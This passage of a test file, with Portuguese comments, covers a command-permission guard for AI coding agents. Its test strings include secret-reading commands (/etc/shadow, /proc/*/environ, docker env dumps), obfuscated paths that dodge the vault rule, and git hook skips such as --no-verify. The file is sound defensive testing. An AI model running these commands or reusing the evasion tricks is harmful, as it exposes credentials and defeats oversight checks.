  ['cofre resolvido (livre): acessos relativo com a sessao no projeto', ['Read', { file_path: 'acessos/a.txt' }], 'liberar', { pastaDaSessao: '/home/jean/projetos/p' }],
  ['cofre resolvido (livre): Grep da palavra no projeto', ['Grep', { pattern: 'acessos', path: '/home/jean/projetos/p/src' }], 'liberar', { pastaDaSessao: '/home/jean/projetos/p' }],
  ['cofre resolvido (livre): Glob no projeto', ['Glob', { pattern: '**/*.ts', path: '/home/jean/projetos/p' }], 'liberar'],
  ['cofre resolvido (livre): Glob a partir da casa mas so em projetos/', ['Glob', { pattern: 'projetos/**/*.ts', path: '/home/jean' }], 'liberar'],
  ['cofre resolvido (livre): grep -r no projeto', bash('grep -r TOKEN ~/projetos/x'), 'liberar'],
  ['cofre resolvido (livre): find -exec no projeto', bash('find ~/projetos -name "*.env" -exec cat {} +'), 'liberar'],
  ['cofre resolvido (livre): cp -r do projeto para a casa', bash('cp -r /home/jean/projetos/x ~'), 'liberar'],
  ['cofre resolvido (livre): ls da casa so lista nomes', bash('ls -la ~'), 'liberar'],
  ['cofre resolvido (livre): node -e que so le HOME', bash(`node -e "console.log(process.env.HOME)"`), 'liberar'],
  ['cofre resolvido (livre): python -c que cita acessos.md por extenso', bash(`python3 -c "print(open('/home/jean/projetos/x/acessos.md').read())"`), 'liberar'],
  ["cofre resolvido: bash -c que monta o nome em variaveis", bash("bash -c 'x=ac; y=essos; cat ~/$x$y/a'"), COFRE],
  ['cofre resolvido: substituicao de comando no lugar do nome', bash('cat ~/$(echo acessos)/x'), COFRE],
  ['cofre resolvido (livre): variavel um nivel abaixo da casa nao e o cofre', bash('cat ~/projetos/$X/a'), 'liberar'],
  ['cofre resolvido (livre): PATH=/home/jean/bin:$PATH nao e caminho com variavel', bash('PATH=/home/jean/bin:$PATH ls'), 'liberar'],

  // ---- Dez/2026, item B: arquivos de configuracao de cliente de banco. ESCREVER, mover, apagar ou linkar e piso; LER segue livre.
  ['cliente de banco: Write em ~/.my.cnf', ['Write', { file_path: '/home/jean/.my.cnf', content: 'x' }], CLIENTE],
  ['cliente de banco: Edit com /./', ['Edit', { file_path: '/home/jean/./.my.cnf', old_string: 'a', new_string: 'b' }], CLIENTE],
  ['cliente de banco: Write em ~/.config/mysql/', ['Write', { file_path: '/home/jean/.config/mysql/x.cnf', content: 'x' }], CLIENTE],
  ['cliente de banco: Write em ~/.pgpass', ['Write', { file_path: '/home/jean/.pgpass', content: 'x' }], CLIENTE],
  ['cliente de banco: Write em ~/.psqlrc', ['Write', { file_path: '/home/jean/.psqlrc', content: 'x' }], CLIENTE],
  ['cliente de banco: Write em ~/.mylogin.cnf', ['Write', { file_path: '/home/jean/.mylogin.cnf', content: 'x' }], CLIENTE],
  ["cliente de banco: printf > ~/.my.cnf", bash("printf '[client]\\ninit-command=x' > ~/.my.cnf"), CLIENTE],
  ['cliente de banco: >> $HOME/.mylogin.cnf', bash('printf x >> $HOME/.mylogin.cnf'), CLIENTE],
  ['cliente de banco: cd ~ && > .psqlrc', bash('cd ~ && printf x > .psqlrc'), CLIENTE],
  ['cliente de banco: tee ~/.pgpass', bash('tee ~/.pgpass'), CLIENTE],
  ['cliente de banco: rm', bash('rm ~/.my.cnf'), CLIENTE],
  ['cliente de banco: mv para fora', bash('mv ~/.my.cnf /home/jean/x'), CLIENTE],
  ['cliente de banco: mv para dentro', bash('mv /home/jean/x ~/.my.cnf'), CLIENTE],
  ['cliente de banco: cp para dentro', bash('cp /home/jean/x ~/.my.cnf'), CLIENTE],
  ['cliente de banco: ln -s para ~/.my.cnf', bash('ln -s /home/jean/x ~/.my.cnf'), CLIENTE],
  ['cliente de banco: ln em ~/.config/mysql.d', bash('ln -sf x ~/.config/mysql.d'), CLIENTE],
  ['cliente de banco: sed -i', bash("sed -i 's/a/b/' ~/.my.cnf"), CLIENTE],
  ['cliente de banco: touch', bash('touch ~/.pgpass'), CLIENTE],
  ['cliente de banco: chmod', bash('chmod 600 ~/.pgpass'), CLIENTE],
  ['cliente de banco: python -c que abre para escrita', bash(`python3 -c "open('/home/jean/.my.cnf','w').write('x')"`), CLIENTE],
  ['cliente de banco: > com glob', bash('cat > ~/.my.c*'), CLIENTE],
  ['cliente de banco: .my.cnf relativo com a sessao no home', ['Write', { file_path: '.my.cnf', content: 'x' }], CLIENTE, { pastaDaSessao: '/home/jean' }],
  ['cliente de banco (livre): Read de ~/.my.cnf', ['Read', { file_path: '/home/jean/.my.cnf' }], 'liberar'],
  ['cliente de banco (livre): cat ~/.my.cnf', bash('cat ~/.my.cnf'), 'liberar'],
  ['cliente de banco (livre): cp de ~/.my.cnf para o projeto', bash('cp ~/.my.cnf /home/jean/projetos/x/bak'), 'liberar'],
  ['cliente de banco (livre): .my.cnf dentro de um projeto', bash('printf x > /home/jean/projetos/x/.my.cnf'), 'copia'],
  ['cliente de banco (livre): .my.cnf relativo com a sessao no projeto', ['Write', { file_path: '.my.cnf', content: 'x' }], 'copia', { pastaDaSessao: '/home/jean/projetos/p' }],
  ['cliente de banco (livre): ls ~/.config', bash('ls -la ~/.config'), 'liberar'],

  // ---- Dez/2026, segunda passada (os contornos que ainda passavam depois da primeira): substituicao no meio do nome, letra escrita por
  // codigo, atalho para a casa inteira, `-C <casa>`, e o cliente de banco chamado por fora (mariadb, host colado, configuracao escondida).
  ['cofre 2a passada: substituicao no meio do nome', bash('cat /home/jean/ac$(echo e)ssos/rein/segredos.env'), COFRE],
  ['cofre 2a passada: variavel no meio do nome', bash('cat ~/ac${x}sos/rein/segredos.env'), COFRE],
  ["cofre 2a passada: aspas ANSI-C com hexadecimal", bash("cat $'/home/jean/\\x61cessos/rein/segredos.env'"), COFRE],
  ["cofre 2a passada: aspas ANSI-C com octal", bash("cat $'/home/jean/\\141cessos/rein/segredos.env'"), COFRE],
  ['cofre 2a passada: ln -s para a casa inteira', bash('ln -s /home/jean /home/jean/projetos/p/casa'), COFRE],
  ['cofre 2a passada: ln -s ~ com um alvo so', bash('ln -s ~ casa'), COFRE],
  ['cofre 2a passada: ln -s para /home', bash('ln -s /home /home/jean/projetos/p/h'), COFRE],
  ['cofre 2a passada: env -C na casa', bash('env -C /home/jean cat acessos/rein/segredos.env'), COFRE],
  ['cofre 2a passada: git -C no cofre', bash('git -C ~/acessos log'), COFRE],
  ['cofre 2a passada: make --directory= na casa', bash('make --directory=/home/jean x'), COFRE],
  ['cofre 2a passada (livre): git -C no projeto', bash('git -C /home/jean/projetos/dkt status --short'), 'liberar'],
  ['cofre 2a passada (livre): grep -C 3 nao e pasta', bash('grep -n -C 3 foo src/a.ts'), 'liberar'],
  ['cofre 2a passada (livre): ln -s entre pastas de projeto', bash('cd /home/jean/worktrees/fase-5 && ln -s /home/jean/projetos/dkt/vendor vendor'), 'liberar'],
  ["cofre 2a passada (livre): $'\\n' e $'\\t' seguem livres", bash("printf 'a\\tb\\n' | cut -d$'\\t' -f1"), 'liberar'],
  ['cofre 2a passada (livre): rm -rf com variavel, rodado da casa', bash('cd ~ && rm -rf $A/provas/narracao'), 'liberar'],
  ['cofre 2a passada (livre): HEAD:$f rodado da casa', bash('cd ~ && git show HEAD:$f | head'), 'liberar'],
  ['banco por fora: mariadb com host', bash('mariadb -h 10.0.0.5 -u u -e "DELETE FROM t"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: mysql com host colado', bash('mysql -h10.0.0.5 -u u -e "select 1"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: mariadb --host=', bash('mariadb --host=db.cliente.com.br -e "select 1"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: mariadb com --defaults-file', bash('mariadb --defaults-file=/home/jean/projetos/p/x.cnf -e "DELETE FROM t"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: mysql com --login-path', bash('mysql --login-path=prod -e "select 1"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: MYSQL_HOME na frente', bash('MYSQL_HOME=/home/jean/projetos/p mariadb -e "select 1"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: env MYSQL_HOST', bash('env MYSQL_HOST=10.0.0.5 mysql -e "select 1"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: psql com URL', bash('psql postgresql://u@db.cliente.com.br/base -c "select 1"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: psql com host=', bash('psql "host=10.0.0.5 dbname=x" -c "select 1"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: PGHOST na frente', bash('PGHOST=10.0.0.5 psql -c "select 1"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: mysqldump com host', bash('mysqldump -h 10.0.0.5 base > /home/jean/projetos/p/d.sql'), 'conecta num banco fora desta maquina'],
  ['banco por fora (livre): mariadb local por extenso', bash('mariadb -h 127.0.0.1 -P 3307 -uroot -e "select 1"'), 'liberar'],
  ['banco por fora (livre): mysql em localhost', bash('mysql --host=localhost -uroot -e "select 1"'), 'liberar'],
  ['banco por fora (livre): mariadb pelo soquete', bash('mariadb -uroot -e "select 1"'), 'liberar'],
  ['banco por fora (livre): docker exec <c> mariadb', bash('docker exec t22626-mariadb mariadb -uroot t22626 -e "select 1"'), 'liberar'],
  ['banco por fora: timeout na frente', bash('timeout 30 mysql -h db.cliente.com.br -u x -e "select 1"'), 'conecta num banco fora desta maquina'],
  ['banco por fora: xargs na frente', bash('echo 1 | xargs -I{} mariadb -h 10.0.0.5 -e "select {}"'), 'conecta num banco fora desta maquina'],
  ['banco por fora (livre): sqlcmd local com -h -1 (cabecalho)', bash('sqlcmd -S mssql -U sa -h -1 -Q "select 1"'), 'liberar'],
  ['banco por fora (livre): psql com URL local', bash('psql postgresql://u@localhost/base -c "select 1"'), 'liberar'],
  ['banco por fora (livre): xargs grep da palavra mysql', bash('ls | xargs grep -l mysql -h'), 'liberar'],
  ['banco por fora (livre): echo de documentacao', bash('echo "use: mysql -h servidor -u usuario"'), 'liberar'],
  ['cliente de banco (livre): o resto da casa nao muda nesta entrega (.bashrc)', bash('echo x > ~/.bashrc'), 'copia'],

  // ------------------------- NOVO: G.22, falsos positivos do revisor do ctrle2
  ['env-modelo: cat .env.example libera', bash('cat .env.example'), 'liberar', { somenteLeitura: true }],
  ['env-modelo: .env.sample libera', bash('cat ctrle2-web/.env.sample'), 'liberar'],
  ['env-modelo: .env.dist libera', bash('cat .env.dist'), 'liberar'],
  ['env-modelo: .env continua segredo', bash('cat .env'), 'toca segredo'],
  ['env-modelo: .env.local continua segredo', bash('cat ctrle2-api/.env.local'), 'toca segredo'],
  ['env-modelo: .env.production continua segredo', bash('cat .env.production'), 'toca segredo'],
  ['env-modelo: .env.example.local continua segredo', bash('cat .env.example.local'), 'toca segredo'],
  ['env-modelo: .env.ambientes continua segredo', bash('cat .env.ambientes'), 'toca segredo'],
  [
    'sed: endereco /regex/ nao e caminho',
    bash(`sed -n '/"scripts"/,/^    }/p' composer.json`),
    'liberar',
    { somenteLeitura: true }
  ],
  ['sed: script com -e nao e caminho', bash("sed -n -e '/^a/p' README.md"), 'liberar'],
  ['awk: programa /regex/ nao e caminho', bash("awk '/^x/{print $1}' notas.txt"), 'liberar'],
  ['sed: arquivo fora do chao continua estacionando', bash("sed -n '1,5p' /etc/passwd"), 'fora de'],
  ['sed: -f com arquivo fora do chao continua estacionando', bash('sed -f /etc/x.sed a.txt'), 'fora de'],
  ['awk: arquivo fora do chao continua estacionando', bash("awk '{print}' /etc/shadow"), 'fora de'],

  // ------------- NOVO: 26/10 (REIN), padrao de grep lido como caminho (tres vezes na noite de 25/10)
  ['grep: padrao /ctrle7/... com -o nao e caminho (caso do executor)', bash(`grep -o '/ctrle7/[^"]*' dist/index.html`), 'liberar'],
  ['grep: padrao /ctrle7/6.6.0/ com -c nao e caminho (caso da guarda de leitura)', bash("grep -c '/ctrle7/6.6.0/' index.html"), 'liberar', { somenteLeitura: true }],
  ['grep: o ARQUIVO depois do padrao continua passando pela regra de pasta', bash("grep -c '/ctrle7/6.6.0/' /var/www/html/ctrle7/api/6.6.0/index.html"), 'fora de /home/jean'],
  ['grep: arquivo dentro das raizes extras (leitura) vale, o padrao nao conta', bash("grep -c '/ctrle7/6.6.0/' /var/www/html/ctrle7/api/6.6.0/index.html"), 'liberar', { somenteLeitura: true, raizesExtras: ['/var/www/html/ctrle7/api/6.6.0'] }],
  ['grep: opcao com valor (-A 3) nao rouba o lugar do padrao', bash("grep -A 3 '/api/v1' src/rotas.ts"), 'liberar'],
  ['grep: -m 5 e --include nao viram padrao nem caminho', bash("grep -rn -m 5 --include '*.ts' '/api/v1' src"), 'liberar'],
  ['grep: -e/--regexp dao o padrao, e os soltos sao arquivos', bash("grep -e '/a/' -e '/b/' notas.txt"), 'liberar'],
  ['grep: -e com arquivo fora do chao continua estacionando', bash("grep -e '/a/' /etc/hosts"), 'fora de /home/jean'],
  ['grep: --regexp=/x/ e -e/x/ (colado) tambem sao padrao', bash("grep --regexp=/x/ notas.txt && grep -e/y/ notas.txt"), 'liberar'],
  ['grep: -f e ARQUIVO de padroes, continua caminho (fora do chao estaciona)', bash('grep -f /etc/padroes.txt notas.txt'), 'fora de /home/jean'],
  ['grep: com -f, o primeiro solto ja e arquivo (nao e padrao)', bash('grep -f padroes.txt /etc/hosts'), 'fora de /home/jean'],
  ['grep: egrep e fgrep seguem a mesma regra', bash("egrep '/a/|/b/' notas.txt; fgrep '/c/' notas.txt"), 'liberar'],
  ['grep: depois de -- o primeiro solto e o padrao', bash("grep -- '/ctrle7/' notas.txt"), 'liberar'],
  ['grep: no fim de um pipe o padrao tambem nao e caminho', bash("ls dist | grep '/assets/'"), 'liberar'],
  ['rg: o primeiro argumento e o padrao, a pasta depois continua caminho', bash("rg '/ctrle7/' src"), 'liberar'],
  ['rg: pasta fora do chao continua estacionando', bash("rg '/ctrle7/' /etc"), 'fora de /home/jean'],
  ['rg: -g com glob e -e nao viram caminho', bash("rg -g '!dist/**' -e '/ctrle7/' src"), 'liberar'],
  ['rg --files: nao ha padrao, o solto e pasta', bash('rg --files /etc'), 'fora de /home/jean'],
  ['grep: nao confunde com outro comando (cat /etc/hosts segue estacionando)', bash('cat /etc/hosts'), 'fora de /home/jean'],

  // -------------------------------------------- NOVO: G.22, /proc/*/environ
  ['proc: /proc/<pid>/environ', bash('cat /proc/1234/environ'), 'ambiente de outro processo'],
  [
    'proc: /proc/self/environ via tr',
    bash("tr '\\0' '\\n' < /proc/self/environ"),
    'ambiente de outro processo'
  ],
  [
    'proc: /proc/*/environ via xargs',
    bash('xargs -0 < /proc/*/environ'),
    'ambiente de outro processo'
  ],

  // -------------------------------------------- NOVO: G.22, docker inspect/exec
  [
    'docker: inspect de um conteiner',
    bash('docker inspect meu_container'),
    'ambiente de um conteiner'
  ],
  [
    'docker: inspect com --format continua batendo',
    bash('docker inspect --format "{{json .Config.Env}}" meu_container'),
    'ambiente de um conteiner'
  ],
  [
    'docker: exec com env',
    bash('docker exec meu_container env'),
    'ambiente de dentro de um conteiner'
  ],
  [
    'docker: exec com printenv',
    bash('docker exec -it meu_container printenv'),
    'ambiente de dentro de um conteiner'
  ],
  // O outro lado: docker comum continua liberado.
  ['docker: ps comum libera', bash('docker ps'), 'liberar'],
  ['docker: compose up libera', bash('docker compose up -d'), 'liberar'],
  [
    'docker: exec rodando teste comum libera',
    bash('docker exec meu_container npm test'),
    'liberar'
  ],

  // -------------------------------------------- NOVO: G.22, ps com ambiente
  ['ps: forma BSD "e" sozinho', bash('ps e'), 'ps com opcao de ambiente'],
  ['ps: eww (BSD, largura + ambiente)', bash('ps eww'), 'ps com opcao de ambiente'],
  ['ps: auxe (BSD, aux + ambiente)', bash('ps auxe'), 'ps com opcao de ambiente'],
  [
    'ps: -o pid,environ (coluna de ambiente)',
    bash('ps -o pid,environ'),
    'ps com opcao de ambiente'
  ],
  [
    'ps: -e do GNU combinado com "e" solto depois',
    bash('ps -e -o pid,cmd e'),
    'ps com opcao de ambiente'
  ],
  // O outro lado: as formas comuns, que NAO sao ambiente, continuam liberadas.
  // Docker (2026-10-19): caminho de DENTRO do contêiner não é chão; a origem do volume, sim.
  ['docker: -e HOME=/tmp e -v pasta:/app com -w /app libera', bash('docker run --rm -u 1000:1000 -e HOME=/tmp -v /home/jean/projetos/rein/Ctrle7Api:/app -w /app ctrle7-php85-test:latest php artisan test'), 'copia'],
  ['docker: comando depois da imagem com caminho do contêiner libera', bash('docker run --rm -v /home/jean/app:/srv img cat /etc/hosts'), 'liberar'],
  ['docker: --mount source dentro da raiz libera', bash('docker run --rm --mount type=bind,source=/home/jean/app,target=/app img ls'), 'copia'],
  ['docker: montar / estaciona', bash('docker run --rm -v /:/host img ls /host'), 'fora de'],
  ['docker: --mount source fora da raiz estaciona', bash('docker run --rm --mount type=bind,source=/etc,target=/x img ls'), 'fora de'],
  ['docker: --env-file fora da raiz estaciona', bash('docker run --rm --env-file /etc/segredo.env img ls'), 'fora de'],
  ['docker: redirecionar a saída para fora da raiz estaciona', bash('docker run --rm img ls > /etc/x'), 'fora de'],
  // O observador do observar_projeto (2026-10-19): a recusa fala do papel dele, não de revisão.
  ['observador: escrita recusada com o texto de observacao', bash('rm notas.txt'), 'sessao e de OBSERVACAO', { somenteLeitura: true, papel: 'observador' }],
  ['revisor: escrita recusada com o texto de revisao', bash('rm notas.txt'), 'sessao e de REVISAO', { somenteLeitura: true }],
  // 2026-10-22: pular o hook de qualidade é piso.
  ['hook: git commit --no-verify estaciona', bash('git commit -m x --no-verify'), 'pular o hook'],
  ['hook: git commit -n estaciona', bash('git commit -n -m x'), 'pular o hook'],
  ['hook: git push --no-verify estaciona', bash('git push --no-verify origin feat/x'), 'pular o hook'],
  ['hook: core.hooksPath vazio estaciona', bash('git -c core.hooksPath=/dev/null commit -m x'), 'pular o hook'],
  ['hook: commit normal com -m continua livre do piso', bash('git status'), 'liberar'],
  // 2026-10-24: o observador quis só LER o core.hooksPath e o piso recusou. Só GRAVAR valor é piso.
  ['hook: ler core.hooksPath (git -C <repo> config) libera', bash('git -C /home/jean/projetos/rein/Ctrle7Api config core.hooksPath'), 'liberar', { somenteLeitura: true, papel: 'observador' }],
  ['hook: git config --get core.hooksPath libera', bash('git config --get core.hooksPath'), 'liberar', { somenteLeitura: true, papel: 'observador' }],
  ['hook: git config --local --get core.hooksPath libera', bash('git config --local --get core.hooksPath'), 'liberar', { somenteLeitura: true, papel: 'observador' }],
  ['hook: git config --list libera', bash('git config --list'), 'liberar', { somenteLeitura: true, papel: 'observador' }],
  ['hook: git config --list | grep hooksPath libera', bash('git config --list | grep -i hookspath'), 'liberar', { somenteLeitura: true, papel: 'observador' }],
  ['hook: gravar core.hooksPath estaciona', bash('git config core.hooksPath /dev/null'), 'pular o hook'],
  ['hook: gravar core.hooksPath --global estaciona', bash('git config --global core.hooksPath .nada'), 'pular o hook'],
  ['hook: gravar core.hooksPath com opcao depois do nome estaciona', bash('git config core.hooksPath .nada --local'), 'pular o hook'],
  ['hook: gravar core.hooksPath vazio estaciona', bash("git -C /home/jean/projetos/x config core.hooksPath ''"), 'pular o hook'],
  ['hook: gravar core.hookspath em minuscula estaciona', bash('git config core.hookspath /x'), 'pular o hook'],
  ['hook: --unset core.hooksPath estaciona', bash('git config --unset core.hooksPath'), 'pular o hook'],
  ['hook: --replace-all core.hooksPath estaciona', bash('git config --replace-all core.hooksPath /x'), 'pular o hook'],
  ['hook: git -C <repo> -c core.hooksPath=x estaciona', bash('git -C /home/jean/projetos/x -c core.hooksPath=/tmp/h commit -m x'), 'pular o hook'],
  ['hook: --config-env=core.hooksPath estaciona', bash('git --config-env=core.hooksPath=VAR commit -m x'), 'pular o hook'],
  ['hook: HUSKY=0 continua estacionando', bash('env HUSKY=0 git commit -m x'), 'pular o hook'],
  // 2026-10-24: grep -rni "a\|b" lia como Rename-Item (alias rni) e virava escrita; no observador, recusa.
  ['observador: grep -rni com \\| entre aspas libera', bash('grep -rni "funcionario\\|vendedor\\|codusuario" /home/jean/projetos/rein/Ctrle7Api/app --include=*.php'), 'liberar', { somenteLeitura: true, papel: 'observador' }],
  ['ps: aux comum libera', bash('ps aux'), 'liberar'],
  ['ps: -ef comum libera (todos os processos, nao ambiente)', bash('ps -ef'), 'liberar'],
  // 2026-10-22 (fase 1 da REIN): no Ctrl-e só se escreve em api/v1; o resto dele é da equipe do Ctrl-e.
  ...(() => {
    const ctrle = '/home/jean/projetos/rein/Ctrle'
    const ctx = { multiRepo: true, cwd: `${ctrle}/api/v1`, escritaRestrita: [{ raiz: ctrle, nome: 'Ctrle', pastas: [`${ctrle}/api/v1`] }] }
    const naRaiz = { ...ctx, cwd: ctrle }
    return [
      ['api/v1: Write dentro de api/v1 libera (com cópia)', ['Write', { file_path: `${ctrle}/api/v1/recursos/Cadastros.php`, content: 'x' }], 'copia', ctx],
      ['api/v1: Edit fora de api/v1 recusa', ['Edit', { file_path: `${ctrle}/includes/classes/ctrle7.class.php`, old_string: 'a', new_string: 'b' }], 'so se escreve em api/v1/', ctx],
      ['api/v1: ler fora de api/v1 libera', ['Read', { file_path: `${ctrle}/includes/classes/ctrle7.class.php` }], 'liberar', ctx],
      ['api/v1: grep no repositorio inteiro libera', bash(`grep -rn dadosListaCliente ${ctrle}/includes`), 'liberar', ctx],
      ['api/v1: rm fora de api/v1 recusa', bash(`rm ${ctrle}/index.php`), 'so se escreve em api/v1/', ctx],
      ['api/v1: comando que escreve sem caminho, rodando na raiz do repositorio, recusa', bash('composer install'), 'so se escreve em api/v1/', naRaiz],
      ['api/v1: sed -i dentro de api/v1 libera', bash('sed -i s/a/b/ recursos/Cadastros.php'), 'liberar', ctx],
      // 2026-10-22, 1.2 da REIN: o executor na raiz do Ctrle não conseguia rodar nem `php -v`.
      ['api/v1: php -v na raiz do repositorio libera', bash('php -v 2>&1; which php'), 'liberar', naRaiz],
      ['api/v1: cd para a pasta da atividade e php libera', bash('cd /home/jean/atividades/x && php prova.php'), 'liberar', naRaiz],
      ['api/v1: php com script fora do repositorio libera', bash('php /home/jean/atividades/x/prova.php 2>&1'), 'liberar', naRaiz],
      ['api/v1: mkdir fora do repositorio libera', bash('mkdir -p /home/jean/atividades/x/provas'), 'liberar', naRaiz],
      ['api/v1: php -r na pasta da atividade libera', bash(`cd /home/jean/atividades/x && php -r "require '${ctrle}/api/v1/lib/App.php';"`), 'liberar', naRaiz],
      ['api/v1: php -r rodando na raiz do repositorio recusa (codigo solto, sem caminho)', bash(`php -r "file_put_contents('x.php', 'y');"`), 'so se escreve em api/v1/', naRaiz],
      ['api/v1: cd para api/v1 e php libera', bash('cd api/v1 && php -l recursos/Cadastros.php'), 'liberar', naRaiz],
      ['api/v1: cd para fora de api/v1 dentro do repositorio e comando sem caminho recusa', bash('cd includes && composer install'), 'so se escreve em api/v1/', naRaiz],
      ['api/v1: cd para fora de api/v1 e escrita relativa recusa', bash('cd includes && touch novo.php'), 'so se escreve em api/v1/', naRaiz],
      ['api/v1: escrita relativa na raiz recusa', bash('touch includes/novo.php'), 'so se escreve em api/v1/', naRaiz],
      // 23/10: subcomando, hash e branch não são caminho.
      ['api/v1: git checkout <hash> -- arquivos de api/v1 libera', bash('git checkout e1d4e179e -- api/v1/README.md api/v1/recursos/Cadastros.php'), 'liberar', naRaiz],
      ['api/v1: git checkout <hash> -- arquivo fora de api/v1 recusa', bash('git checkout e1d4e179e -- includes/classes/ctrle7.class.php'), 'so se escreve em api/v1/', naRaiz],
      ['api/v1: git reset para outra branch na raiz recusa', bash('git reset --soft origin/6.6.0.1'), 'so se escreve em api/v1/', naRaiz],
      ['api/v1: mkdir sem extensao na raiz recusa', bash('mkdir provas'), 'so se escreve em api/v1/', naRaiz],
      ['api/v1: outro repositorio do projeto nao e afetado', ['Write', { file_path: '/home/jean/projetos/rein/Ctrle7Api/app/X.php', content: 'x' }], 'copia', { ...ctx, cwd: '/home/jean/projetos/rein/Ctrle7Api' }]
    ]
  })()
]

// ======================================================================================================
// 2026-10-25 — reavaliação das atividades da semana (docs/REAVALIACAO-CAPACIDADES.md, item 8): as leituras que o
// envelope ainda barrava, e o vizinho perigoso de cada uma que CONTINUA barrado.
// ======================================================================================================
{
  const OBS = { somenteLeitura: true, papel: 'observador' }
  const AMB = { somenteLeitura: true, papel: 'ambiente' }
  const REV = { somenteLeitura: true }
  const P = '/home/jean/projetos/x'
  const NEG_OBS = 'sessao e de OBSERVACAO'
  const liberar = (grupo, ctx, cmds) => cmds.map((c) => [`${grupo}: ${c}`, bash(c), 'liberar', ctx])
  const barrar = (grupo, ctx, motivo, cmds) => cmds.map((c) => [`${grupo}: ${c}`, bash(c), motivo, ctx])

  // --- 1. leituras que passam (observador, e uma amostra na consulta de ambiente e no revisor)
  const LEITURAS = [
    'id', 'groups', 'umask', 'id -un', `md5sum ${P}/a.php`, 'sha256sum a.tgz', `sha256sum ${P}/a.tgz | cut -c1-8`,
    `php -l ${P}/app/A.php`, 'php -l "a b.php"', 'php -l ~/projetos/x/a.php', 'php -l app/A.php app/B.php',
    `git -C ${P} grep -n foo`, `git -C ${P} ls-tree HEAD`, `git -C ${P} ls-tree -r --name-only HEAD app`,
    `git -C ${P} tag --list`, `git -C ${P} tag -l 'v*'`, `git -C ${P} tag`, `git -C ${P} tag --contains abc123`,
    `git -C ${P} branch --contains abc123`, `git -C ${P} branch --show-current`, `git -C ${P} branch -a`, `git -C ${P} branch --list 'feat/*'`, `git -C ${P} branch -vv`,
    `npm run typecheck --prefix ${P}/web`, `npm --prefix ${P}/web run typecheck`, `npm test --prefix ${P}/web`,
    'docker images', 'docker image ls', 'docker image inspect ctrle7-php85-test:latest', 'docker ps', 'docker ps -a --format "{{.Names}}"', 'docker ps --filter "status=running"',
    'node --version', 'npm --version', 'php --version', 'getent group docker',
    `cd ${P} && git log --oneline | head -5`, `cd ${P} && git status --short && git diff --stat | tail -3`,
    `find ${P}/app -name '*.php' | xargs grep -n foo`, `find ${P}/app -name '*.php' -print0 | xargs -0 grep -ln foo`,
    `find ${P}/app -name '*.php' -exec grep -n foo {} +`, `find ${P}/app -type f -exec grep -l foo {} \\;`,
    `for f in ${P}/a ${P}/b; do wc -l "$f"; done`, 'for f in app/*.php; do php -l "$f"; done', 'for f in a b; do echo "== $f"; md5sum "$f"; done | head -5',
    `for f in $(ls ${P}/app); do wc -l ${P}/app/$f; done`
  ]
  CASOS.push(...liberar('25/10 leitura (observador)', OBS, LEITURAS))
  CASOS.push(...liberar('25/10 leitura (ambiente)', AMB, ['id', 'groups', 'php --version', 'docker ps', 'docker images', 'getent group docker', `php -l ${P}/app/A.php`, `git -C ${P} ls-tree HEAD`, `git -C ${P} tag --list`, `find ${P}/app -name '*.php' | xargs grep -n foo`]))
  CASOS.push(...liberar('25/10 leitura (revisor)', REV, ['id', 'node --version', `git -C ${P} grep -n foo`, `git -C ${P} branch --show-current`, 'docker ps', 'for f in a b; do cat "$f"; done']))

  // --- 1b. o vizinho perigoso de cada uma
  CASOS.push(
    ...barrar('25/10 barrado (observador)', OBS, NEG_OBS, [
      'umask 077', 'id; rm x', 'id > saida', 'md5sum a > b', 'php -l -r "system(1);"', 'php -l a.php; rm b',
      `git -C ${P} branch nova`, `git -C ${P} branch -d x`, `git -C ${P} branch -D x`, `git -C ${P} branch -m a b`, `git -C ${P} branch --set-upstream-to=origin/x`,
      `git -C ${P} tag v1`, `git -C ${P} tag -d v1`, `git -C ${P} tag -a v1 -m x`, `git -C ${P} remote add x u`, `git -C ${P} remote set-url origin x`, `git -C ${P} remote update`,
      `git -C ${P} diff --output=saida`, `git -C ${P} grep -O"touch x" foo`, `git -C ${P} fetch`, `git -C ${P} pull`, `git -C ${P} checkout x`,
      'docker rm x', 'docker rmi x', 'docker run x', 'docker exec x ls', 'docker image rm x', 'docker image prune', 'docker ps -q | xargs docker rm', 'docker system prune',
      `find ${P} -delete`, `find ${P} -exec touch {} \\;`, `find ${P} -fprint saida`, 'sed -n -i s/a/b/ f', "sed -n '/foo/w saida' f",
      'xargs rm', 'ls | xargs rm', "ls | xargs -I{} sh -c 'cat {}'",
      'for f in *; do rm $f; done', 'for f in a; do cat $f > out; done', 'for f in a; do echo $(touch x); done', 'for f in $(rm x); do cat $f; done', 'for f in a; do cat $f; done > out',
      'for f in a; do touch $f; done', 'for f in a; do git branch -D $f; done', 'for f in a; do cat $f; done; rm x',
      `npm run build --prefix ${P}/web`, `npm install --prefix ${P}/web`
    ]),
    ...barrar('25/10 barrado (ambiente)', AMB, 'consulta a ambiente compartilhado so le', ['umask 077', 'docker rm x', `git -C ${P} branch -D x`, 'for f in *; do rm $f; done', 'docker ps -q | xargs docker rm']),
    ['25/10 barrado: docker inspect de contêiner segue no piso', bash('docker inspect foo'), 'ambiente de um conteiner', OBS],
    ['25/10 barrado: docker exec ... env segue no piso', bash('docker exec x env'), 'ambiente de dentro de um conteiner', OBS]
  )

  // --- 1c. npm --prefix com o script que o ambiente declara
  const DECL = { ...OBS, comandosDeTeste: ['npm run types:check'] }
  CASOS.push(
    ['25/10 npm: script declarado com --prefix libera', bash(`npm run types:check --prefix ${P}/web`), 'liberar', DECL],
    ['25/10 npm: script declarado com --prefix antes do run libera', bash(`npm --prefix ${P}/web run types:check`), 'liberar', DECL],
    ['25/10 npm: script NÃO declarado com --prefix segue recusado', bash(`npm run build --prefix ${P}/web`), NEG_OBS, DECL],
    ['25/10 npm: script declarado com cauda de shell recusa', bash(`npm run types:check --prefix ${P}/web && rm -rf x`), NEG_OBS, DECL],
    ['25/10 npm: --prefix fora do chão recusa', bash('npm run types:check --prefix /etc/web'), 'esta fora de /home/jean', DECL],
    // 2026-10-25: lint não é corredor comum (no Ctrle7Web é `eslint . --fix`, que reescreve arquivo)
    ['25/10 npm: lint não declarado é recusado', bash(`npm run lint --prefix ${P}/web`), NEG_OBS, DECL],
